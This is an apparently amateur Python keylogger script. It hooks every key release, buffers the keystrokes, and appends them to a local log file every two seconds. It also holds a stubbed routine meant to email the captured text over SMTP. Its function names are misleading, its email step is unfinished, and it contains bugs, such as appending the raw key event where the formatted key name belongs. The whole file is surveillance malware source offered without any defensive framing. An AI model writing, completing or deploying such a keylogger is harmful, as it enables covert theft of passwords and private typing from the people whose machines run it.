#PYTHON SCRPT BHY RP
import keyboard
import time
import threading as thr
import smtplib as smtp
from email.mime.text import MIMEText

sender_mailable_status = False
cadence = 2.0
key_threshold = 1.0
log_file = "keylog_test.txt"
crono = time.time()
capture = ""
_lock = thr.Lock()

global_email_username = ""
global_email_password = ""
global_smpt_conntection = ""

def __on_define_key_shortcuts(input) : 
    global capture, crono

    try :
        keypress_name = input.name

        if keypress_name in ('space', 'backspace') : keypress_name = " "
        elif keypress_name == 'enter' : keypress_name = "[ENTER]\n"
        elif len(keypress_name) > 1 : keypress_name = f"[{keypress_name}]"

        now = time.time()
        
        with _lock :
            if now - crono > key_threshold :
                capture += "\n\n"

            capture += input
            crono = time.time()

        with _lock : print(f"Captured debug (len): {len(capture)}")
    except Exception as e :
        print(f"On key shortcut defined exception: {e}")

def __notifyable() :
    global capture
    
    try :
        print('DEBUG: Executing notifyable process on input keyshortcut')

        with _lock : data = capture

        if data :
            if sender_mailable_status :
                success = __defineEmailServiceNotification(global_email_username, global_email_password, capture)

                if success: 
                    with _lock : capture = ""
                    print("DEBUG: data indexed, serialized and detected for email sending")
            else : 
                __store_recording_input_files()
                
                with _lock : capture = ""

            difiered = thr.Timer(cadence, __notifyable)
            difiered.daemon = 1
            difiered.start()
                
    except Exception as e :
        print('')

def __store_recording_input_files() :
    global capture

    try :
        with _lock : data = capture

        if not data :
            print("DEBUG: no data indexed, serialized or detected for storeing") 
            return

        with open (f"{log_file}", "a") as processed_file :
            print(capture)
            processed_file.write(capture)
        
        print ("DEBUG: data indexed, serialized and detected for storeing")
    except Exception as e :
        print()


def __defineEmailServiceNotification(username, password, mail_body) :
    #smpt email connection
    return True

#__store_recording_input_files('fewgewgw')

keyboard.on_release(__on_define_key_shortcuts)
__notifyable()
keyboard.wait()